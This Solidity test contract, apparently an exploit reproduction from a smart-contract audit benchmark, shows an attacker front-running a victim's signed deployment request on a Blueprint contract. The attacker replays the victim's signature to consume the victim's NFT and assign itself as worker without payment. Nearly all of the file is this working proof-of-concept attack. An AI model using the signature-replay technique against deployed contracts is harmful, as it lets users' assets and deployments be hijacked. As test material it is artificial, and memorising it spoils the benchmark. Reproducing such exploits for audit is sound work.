// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../MockERC20.sol";

contract Exploit_225_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        nft.mint(victim, 1);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pid, proposal, attacker, url, sig, 1);

        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "victim NFT not consumed");
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(reqId != bytes32(0), "no request created for victim");
        (, address deployWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(deployWorker, attacker, "attacker not assigned as worker");
        assertEq(mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578)), 0, "payment unexpectedly made");
    }
}
